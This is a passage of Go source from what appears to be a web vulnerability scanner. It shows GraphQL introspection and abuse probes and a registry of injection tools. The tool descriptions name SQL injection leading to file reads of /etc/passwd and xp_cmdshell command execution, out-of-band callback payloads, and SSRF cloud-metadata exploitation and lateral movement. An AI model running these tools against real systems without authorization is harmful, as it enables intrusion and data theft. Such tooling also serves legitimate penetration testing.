		r := s.postJSON(ctx, ep, body, nil)
		if !respOK(r) || r.Status != 200 {
			continue
		}
		types, muts, queries, ok := hasGraphQLSchema(r.Text)
		if ok || types > 0 {
			res["endpoints"] = []string{ep}
			res["introspection"] = ok
			res["types_found"] = types
			res["mutation_fields"] = muts
			res["query_fields"] = queries
			res["vulnerable"] = true
			addFinding(res, findingSpec{
				Type: "graphql_introspection", Severity: "medium", Title: "GraphQL 内省开启",
				URL: ep, Evidence: fmt.Sprintf("内省返回 %d 个类型", types),
				ConfidenceScore: 0.75,
			})
			break
		}
	}
	if v, _ := res["vulnerable"].(bool); !v {
		for i, ep := range endpoints {
			if i >= 3 {
				break
			}
			r := s.get(ctx, ep, nil)
			if respOK(r) && r.Status == 200 && strings.Contains(strings.ToLower(r.Text), "graphql") {
				res["endpoints"] = []string{ep}
				res["vulnerable"] = true
				addFinding(res, findingSpec{
					Type: "graphql_endpoint", Severity: "low", Title: "发现 GraphQL 端点",
					URL: ep, Evidence: "GET 响应包含 graphql 标识", ConfidenceScore: 0.5,
				})
				break
			}
		}
	}
	if v, _ := res["vulnerable"].(bool); !v {
		simple := map[string]any{"query": "{ __typename }"}
		for _, ep := range endpoints[:min(3, len(endpoints))] {
			r := s.postJSON(ctx, ep, simple, nil)
			if respOK(r) && r.Status == 200 && strings.Contains(r.Text, "__typename") {
				res["endpoints"] = []string{ep}
				res["vulnerable"] = true
				addFinding(res, findingSpec{
					Type: "graphql_endpoint", Severity: "low", Title: "GraphQL 端点响应 __typename",
					URL: ep, Evidence: respPreview(r, 100), ConfidenceScore: 0.55,
				})
				break
			}
		}
	}
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func graphqlScanRun(ctx context.Context, args callArgs) (any, error) { return graphqlScan(ctx, args) }

func graphqlAbuseRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	res := newResult("graphql-abuse", rawURL)
	res["url"] = rawURL
	res["endpoint"] = ""
	res["introspection"] = false
	res["types"] = 0
	res["mutations"] = []string{}
	res["batching"] = false
	res["field_suggestions"] = false
	res["deep_query"] = false
	endpoints := graphqlEndpointList(rawURL)
	info := probeGraphQLSchema(ctx, s, endpoints)
	if info.Endpoint != "" {
		res["endpoint"] = info.Endpoint
		res["introspection"] = info.Introspection
		res["types"] = info.Types
		if info.Mutations != nil {
			res["mutations"] = info.Mutations
		}
		if info.Introspection {
			res["vulnerable"] = true
			addFinding(res, findingSpec{
				Type: "graphql_introspection", Severity: "medium", Title: "GraphQL 内省开启",
				URL: info.Endpoint, Evidence: fmt.Sprintf("返回 %d 个类型", info.Types),
				ConfidenceScore: 0.75,
			})
		}
	}
	ep := info.Endpoint
	if ep == "" {
		ep = endpoints[0]
	}
	// Batch query.
	batchBody := []map[string]any{{"query": "{ __typename }"}, {"query": "{ __typename }"}}
	br := s.request(ctx, ep, reqOpts{Method: "POST", JSON: batchBody})
	if respOK(br) && br.Status == 200 {
		var arr []any
		if json.Unmarshal(br.Body, &arr) == nil && len(arr) == 2 {
			res["batching"] = true
			addFinding(res, findingSpec{
				Type: "graphql_batching", Severity: "low", Title: "GraphQL 批量查询被接受",
				URL: ep, Evidence: "数组批量查询返回 2 个结果", ConfidenceScore: 0.55,
			})
		}
	}
	// Field suggestion.
	suggestBody := map[string]any{"query": "{ noSuchFieldName_AIMY_" + randomID(4) + " }"}
	sr := s.postJSON(ctx, ep, suggestBody, nil)
	if respOK(sr) && strings.Contains(strings.ToLower(sr.Text), "did you mean") {
		res["field_suggestions"] = true
		addFinding(res, findingSpec{
			Type: "graphql_suggestions", Severity: "low", Title: "GraphQL 字段建议泄露",
			URL: ep, Evidence: respPreview(sr, 120), ConfidenceScore: 0.5,
		})
	}
	// Deep nested query.
	deepQuery := "{ " + strings.Repeat("node { ", 12) + "__typename" + strings.Repeat(" }", 12) + " }"
	dr := s.postJSON(ctx, ep, map[string]any{"query": deepQuery}, nil)
	if respOK(dr) && dr.Status == 200 && !strings.Contains(strings.ToLower(dr.Text), "too deep") &&
		!strings.Contains(strings.ToLower(dr.Text), "depth") {
		res["deep_query"] = true
	}
	// Circular fragments / alias batching.
	aliasFields := strings.Builder{}
	for i := 0; i < 30; i++ {
		fmt.Fprintf(&aliasFields, "a%d: __typename ", i)
	}
	ar := s.postJSON(ctx, ep, map[string]any{"query": "{ " + aliasFields.String() + "}"}, nil)
	if respOK(ar) && ar.Status == 200 && strings.Contains(ar.Text, `"a0"`) {
		res["alias_batching"] = true
	}
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- injection tool registry ------------------------------------------------

func injectionTools() []toolDef {
	return []toolDef{
		netTool("sqlcheck", "SQL 注入检测（报错/布尔/时间/UNION 回显）", injectArgs("id"), sqliScanRun),
		netTool("sqli-blind", "SQL 盲注利用（布尔/时间盲注确认与数据提取）", injectArgs("id",
			boolArg("skip_time", "跳过时间盲注试探"),
			optStr("extract", "设为 none 跳过布尔提取"),
		), sqliBlindRun),
		netTool("sqli-oob", "OOB SQL 注入（发送 DNS/HTTP 回连载荷并检测即时错误）", []argSpec{
			urlArg(), paramArg("id"), optStr("domain", "OOB 回连域名（默认 oob.local）"),
		}, sqliOobRun),
		netTool("sqli-second-order", "二阶 SQL 注入检测（存储后二次渲染触发）", injectArgs("id"), sqliSecondOrderRun),
		netTool("sqli-weaponize", "SQL 注入数据提取（布尔盲注逐字提取 database()）", injectArgs("id"), sqliWeaponizeRun),
		netTool("sqli-rce", "SQLi→文件读取/写入/命令执行（LOAD_FILE / OUTFILE / xp_cmdshell）", injectArgs("id",
			enumArg("mode", "利用方向", false, "auto", "read", "write", "cmd"),
			optStr("path", "读取的绝对路径（默认 /etc/passwd）"),
			optStr("write_path", "写入的绝对路径"),
			optStr("fetch_base", "写入后 HTTP 验证站点根"),
			enumArg("dbms", "数据库类型", false, "mysql", "mssql", "postgresql"),
		), sqliRceRun),
		netTool("xsscheck", "XSS 检测（反射上下文识别 + 多载荷验证）", injectArgs("q",
			enumArg("context", "反射上下文 html/attr/js/all", false, "html", "attr", "js", "all"),
		), xssScanRun),
		netTool("xss-validate", "XSS 验证（上下文反射与可执行性确认）", injectArgs("q",
			enumArg("context", "反射上下文 html/attr/js/all", false, "html", "attr", "js", "all"),
		), xssValidateRun),
		netTool("xss-verify", "浏览器级 XSS 验证（使用服务端未转义反射确认）", injectArgs("q"), xssVerifyRun),
		netTool("xss-store", "存储型 XSS 检测（写入后二次渲染，先证存储再做转义判定）", injectArgs("comment",
			optStr("store_url", "写入端点（默认同 url）"),
			optStr("fetch_url", "二次渲染端点（默认同 url）"),
			boolArg("json_body", "以 JSON body 提交"),
		), xssStoreRun),
		netTool("dom-xss", "DOM XSS 检测（静态分析 source/sink 配对）", []argSpec{urlArg()}, domXssRun),
		netTool("cmdi", "命令注入检测（回显/时间盲注）", injectArgs("cmd"), cmdiScanRun),
		netTool("ssti", "服务端模板注入检测（算式求值/引擎指纹/时间盲注/RCE）", injectArgs("name"), sstiScanRun),
		netTool("ssti-store", "存储型 SSTI 检测（写入后模板渲染，用随机算式乘积判定求值）", injectArgs("name",
			optStr("store_url", "写入端点（默认同 url）"),
			optStr("fetch_url", "渲染端点（默认同 url）"),
			boolArg("json_body", "以 JSON body 提交"),
		), sstiStoreRun),
		netTool("ssrf", "SSRF 检测（文件读取/云元数据/内网可达）", injectArgs("url"), ssrfScanRun),
		netTool("ssrf-pwn", "SSRF 文件读取与云元数据利用", injectArgs("url"), ssrfPwnRun),
		netTool("ssrf-lateral", "SSRF 横向移动探测", injectArgs("url"), ssrfLateralRun),
		netTool("nosqli", "NoSQL 注入检测（报错/布尔/JSON 操作符/时间）", injectArgs("id"), nosqliScanRun),
		netTool("lfi", "本地文件包含检测（路径穿越/编码绕过/PHP 包装器/日志投毒）", injectArgs("file"), lfiScanRun),
		netTool("xxe", "XXE XML 外部实体检测", []argSpec{
			urlArg(), optStr("param", "表单参数名（默认以 XML 请求体提交）"),
		}, xxeScanRun),
		netTool("deser", "反序列化检测（PHP/Java/YAML/JSON）", []argSpec{
			urlArg(), optStr("param", "承载载荷的参数名"),
		}, deserScanRun),
		netTool("proto-pollution", "原型链污染检测（GET/POST/JSON/深度合并）", []argSpec{
			urlArg(), optStr("param", "参数名"),
		}, protoPollutionRun),
		netTool("graphql", "GraphQL 扫描（端点发现与内省检测）", []argSpec{urlArg()}, graphqlScanRun),
		netTool("graphql-abuse", "GraphQL 高级利用（内省/批量/深度/字段建议）", []argSpec{urlArg()}, graphqlAbuseRun),
	}
}

// --- helper used by other modules -------------------------------------------

func sortMapKeys(m map[string]any) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}
